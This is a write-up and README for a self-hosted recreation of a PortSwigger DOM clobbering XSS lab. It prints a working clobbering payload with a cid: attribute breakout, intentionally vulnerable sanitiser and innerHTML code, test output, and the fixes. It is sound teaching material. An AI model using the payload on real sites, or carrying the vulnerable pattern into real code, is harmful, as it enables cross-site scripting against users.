# Lab: Exploiting DOM clobbering to enable XSS

> **PortSwigger Web Security Academy — EXPERT** · white-box reimplementation (Node.js/Express + Docker)
>
> **Original lab URL:** https://portswigger.net/web-security/dom-based-vulnerabilities/dom-clobbering/lab-dom-xss-enabling
> **Objective:** exploit DOM clobbering to inject a payload that calls `alert(1)` through a client-side comment rendering script that trusts a clobberable global variable.

A hands-on, white-box recreation: the blog sanitises comments with a DOMPurify-like filter (which allows the `cid:` protocol), but the client-side JavaScript that renders comments uses a **clobberable global variable** (`window.defaultAvatar`) as a fallback. You inject HTML that clobbers this variable, causing attacker-controlled data to flow into an `<img src>` attribute via `innerHTML` — where a `cid:"` payload breaks out of the attribute and injects an `onerror` handler.

---

## 1. TL;DR — run it

```bash
docker compose up --build
```

| Service | URL | What it runs |
|---|---|---|
| `lab` | http://localhost:5200 | **Vulnerable** server (`server.js`) — attack this one |
| `lab-secure` | http://localhost:5201 | **Fixed** server (`secure-server.js`) — compare, see the fixes |

No Docker? `npm install && npm start` (Node >= 18).

```bash
# Rebuild after editing code
docker compose up --build -d
# Watch logs
docker compose logs -f lab
```

---

## 2. The challenge

The app is a blog with comments. Comments are sanitised on the server side — `<script>`, `<iframe>`, `<object>`, `<embed>` tags and `on*` event handler attributes are stripped. However, the sanitiser **allows the `cid:` URL protocol** in `href` and `src` attributes (this mirrors real DOMPurify behaviour, which permits `cid:` by default).

The vulnerability is in the **client-side JavaScript** that renders comments. The script [`public/loadCommentsWithDomClobbering.js`](public/loadCommentsWithDomClobbering.js) contains this pattern:

```js
let defaultAvatar = window.defaultAvatar || { avatar: '/resources/images/avatarDefault.svg' };
```

If `window.defaultAvatar` is **undefined**, it falls back to a safe default. But if an attacker can **clobber** `window.defaultAvatar` by injecting HTML with `id="defaultAvatar"` elements, the fallback object is replaced with attacker-controlled data.

---

## 3. Step-by-step solution (mirrors the official one)

### Step 1 — confirm the comment reflection

Post a simple comment and load the blog post. The comment HTML is rendered inside a hidden `<div id="raw-comments">` so that DOM clobbering anchors can take effect.

### Step 2 — understand DOM clobbering

**DOM clobbering** is a technique where HTML elements with `id` or `name` attributes create global JavaScript variables on the `window` object. For example:

```html
<a id="defaultAvatar">...</a>
```

This makes `window.defaultAvatar` reference the `<a>` element. If multiple elements share the same `id`, `window.defaultAvatar` becomes an **HTMLCollection** (an array-like object).

Even more powerful: an HTMLCollection supports **named property access**. If an element inside the collection has a `name` attribute, you can access it as a property:

```html
<a id="defaultAvatar"><a id="defaultAvatar" name="avatar" href="...">
```

Now `window.defaultAvatar.avatar` returns the second `<a>` element, and `window.defaultAvatar.avatar.href` returns its `href` value.

### Step 3 — the exploit payload

Post the following comment:

```html
<a id=defaultAvatar><a id=defaultAvatar name=avatar href="cid:&quot;onerror=alert(1)//">
```

**Decoded `href` value:**

```
cid:"onerror=alert(1)//
```

**What happens:**

1. The two `<a id=defaultAvatar>` tags clobber `window.defaultAvatar` into an HTMLCollection
2. `window.defaultAvatar.avatar` returns the second `<a>` element (via named property access)
3. `window.defaultAvatar.avatar.href` returns `cid:"onerror=alert(1)//`
4. The vulnerable script uses this value to build an `<img>` tag via `innerHTML`:

   ```js
   tempDiv.innerHTML = '<img class="avatar" src="' + avatarUrl + '" alt="avatar">';
   ```

5. The HTML parser processes the string and sees:

   ```html
   <img class="avatar" src="cid:" onerror=alert(1)//" alt="avatar">
   ```

6. The `"` inside `cid:"` **breaks out of the `src` attribute**, creating a new `onerror` attribute
7. The `<img>` tries to load `cid:` (which fails), triggering `onerror`
8. `alert(1)` fires → XSS achieved

> **Key insight:** `img.setAttribute('src', 'cid:"onerror=alert(1)//')` would NOT work — the browser treats it as a literal string. The exploit only works because the script uses **`innerHTML`** (which invokes the HTML parser) rather than `createElement` + `setAttribute`.

---

## 4. White-box: what the vulnerable code actually looks like

### Server side — [`server.js`](server.js)

```js
// Sanitisation: strips dangerous tags and on* attributes
// BUT allows cid: protocol (like real DOMPurify)
function sanitizeComment(html) {
    return html
        .replace(/<script[\s\S]*?<\/script>/gi, '')
        .replace(/<iframe[\s\S]*?<\/iframe>/gi, '')
        .replace(/\son\w+\s*=\s*"[^"]*"/gi, '')
        .replace(/\son\w+\s*=\s*'[^']*'/gi, '')
        .replace(/\son\w+\s*=\s*[^\s>]+/gi, '');
}
```

The sanitiser does **not** strip `cid:` URLs, `id` attributes, or `name` attributes — all of which are needed for DOM clobbering.

### Client side — [`public/loadCommentsWithDomClobbering.js`](public/loadCommentsWithDomClobbering.js)

```js
// VULNERABILITY: trusts a clobberable global variable
let defaultAvatar = window.defaultAvatar || { avatar: '/resources/images/avatarDefault.svg' };

// ... for each comment ...
let avatarUrl = comment.avatar || defaultAvatar.avatar;

// VULNERABILITY: uses innerHTML, which invokes the HTML parser
// The parser will interpret cid:"onerror=alert(1)// as breaking out of src
let tempDiv = document.createElement('div');
tempDiv.innerHTML = '<img class="avatar" src="' + avatarUrl + '" alt="avatar">';
```

**Data flow of the attack:**

```
attacker comment
   │  <a id=defaultAvatar><a id=defaultAvatar name=avatar href="cid:"onerror=alert(1)//">
   ▼
server sanitises → cid: allowed, id/name allowed → comment stored
   │
   ▼
blog post page loads
   │  raw HTML in <div id="raw-comments"> → browser creates DOM
   │  window.defaultAvatar = HTMLCollection of two <a> elements
   ▼
loadCommentsWithDomClobbering.js runs
   │  let defaultAvatar = window.defaultAvatar || {avatar: default}
   │  → window.defaultAvatar is clobbered → fallback NOT used
   │  → defaultAvatar.avatar = <a name=avatar> element
   │  → defaultAvatar.avatar.href = 'cid:"onerror=alert(1)//'
   ▼
img built via innerHTML
   │  '<img src="' + 'cid:"onerror=alert(1)//' + '">'
   │  → parser sees: src="cid:" onerror=alert(1)//"
   │  → attribute breakout!
   ▼
img fails to load → onerror fires → alert(1)  ← XSS
```

---

## 5. DOM clobbering deep-dive

**DOM clobbering** exploits the fact that the browser exposes named DOM elements as properties of `window` (and of their parent elements). This is a legacy HTML behaviour that was never fully removed for backwards compatibility.

| HTML | JavaScript access |
|---|---|
| `<a id="foo">` | `window.foo` → the `<a>` element |
| `<form id="foo"><input name="bar"></form>` | `window.foo.bar` → the `<input>` element |
| `<a id="foo"><a id="foo" name="bar" href="...">` | `window.foo` → HTMLCollection; `window.foo.bar` → second `<a>` |

**Why HTMLCollection named access works:**

When multiple elements share the same `id`, `window[id]` returns an `HTMLCollection`. HTMLCollection supports named property access via the `name` attribute of its child elements. So `collection.namedItem('avatar')` and `collection.avatar` both return the element with `name="avatar"`.

**Why `cid:` is dangerous:**

The `cid:` (Content-ID) protocol is used in email to reference MIME attachments. DOMPurify allows it by default because it's considered safe in most contexts. However, when a `cid:` URL containing a double-quote (`"`) is injected into an HTML attribute via `innerHTML`, the quote breaks out of the attribute — enabling attribute injection.

---

## 6. Verification with Puppeteer

The `tests/verify.js` script uses Puppeteer (headless Chromium) to automate the full verification:

```bash
cd tests
npm install
node verify.js
```

Expected output:

```
=== Lab: Exploiting DOM clobbering to enable XSS (EXPERT) ===
Using Puppeteer (headless Chrome) for browser-accurate testing

=== Testing VULNERABLE server (port 5200) ===
[OK]   Exploit comment posted successfully
[OK]   Second comment posted successfully
[OK]   alert() was called on vulnerable server -- message="1"
[OK]   alert message is "1" (correct: alert(1))
[OK]   window.defaultAvatar was clobbered by DOM
[OK]   Avatar img has onerror attribute (attribute breakout worked)

=== Testing SECURE server (port 5201) ===
[OK]   alert() was NOT called on secure server
[OK]   cid: protocol was stripped on secure server
[OK]   Avatar img uses safe default URL on secure server

=== Testing NORMAL page (no exploit) ===
[OK]   No alert on page without exploit comments
[OK]   Page loads with correct title

========================================
RESULT: SOLVED (11 passed, 0 failed)
========================================
```

---

## 7. The fixes ([`secure-server.js`](secure-server.js) + [`public/loadCommentsSecure.js`](public/loadCommentsSecure.js))

The secure build (port **5201**) applies two fixes:

### Fix #1 — Don't trust clobberable global variables

```js
// VULNERABLE:
let defaultAvatar = window.defaultAvatar || { avatar: '/default.svg' };

// SECURE: use a local constant — cannot be clobbered by DOM elements
const DEFAULT_AVATAR = { avatar: '/resources/images/avatarDefault.svg' };
let defaultAvatar = DEFAULT_AVATAR;
```

### Fix #2 — Validate URL protocols

```js
// SECURE: only allow http/https/relative URLs
function isSafeUrl(url) {
    if (!url) return false;
    const lower = url.toLowerCase().trim();
    if (lower.startsWith('cid:')) return false;
    if (lower.startsWith('javascript:')) return false;
    if (lower.startsWith('data:')) return false;
    return true;
}
```

The secure server also strips `cid:`, `javascript:`, `data:`, `vbscript:`, and `file:` protocols from `href` and `src` attributes during sanitisation.

| Attack input | Vulnerable (5200) | Fixed (5201) |
|---|---|---|
| `<a id=defaultAvatar><a id=defaultAvatar name=avatar href="cid:"onerror=alert(1)//">` | **alert(1) fires** | `cid:` stripped, no clobbering, safe default used |
| `<a id=defaultAvatar><a id=defaultAvatar name=avatar href="javascript:alert(1)">` | clobbering works but `javascript:` in href is a link, not auto-executed | `javascript:` stripped |
| Normal comment with avatar URL | renders normally | renders normally |

---

## 8. Learning checklist

- [ ] Explain what DOM clobbering is and how `id`/`name` attributes create global variables.
- [ ] Explain how HTMLCollection named property access works.
- [ ] Explain why `innerHTML` is more dangerous than `createElement` + `setAttribute`.
- [ ] Explain how `cid:"` breaks out of an HTML attribute.
- [ ] Explain why `window.defaultAvatar || {default}` is a clobberable pattern.
- [ ] Explain the fixes: local constants + URL protocol validation.
- [ ] Reproduce the official solution against `localhost:5200`.

---

*White-box reimplementation for the [PortSwigger Labs write-ups collection](../../../README.md). Source: PortSwigger Web Security Academy — [Exploiting DOM clobbering to enable XSS](https://portswigger.net/web-security/dom-based-vulnerabilities/dom-clobbering/lab-dom-xss-enabling).*
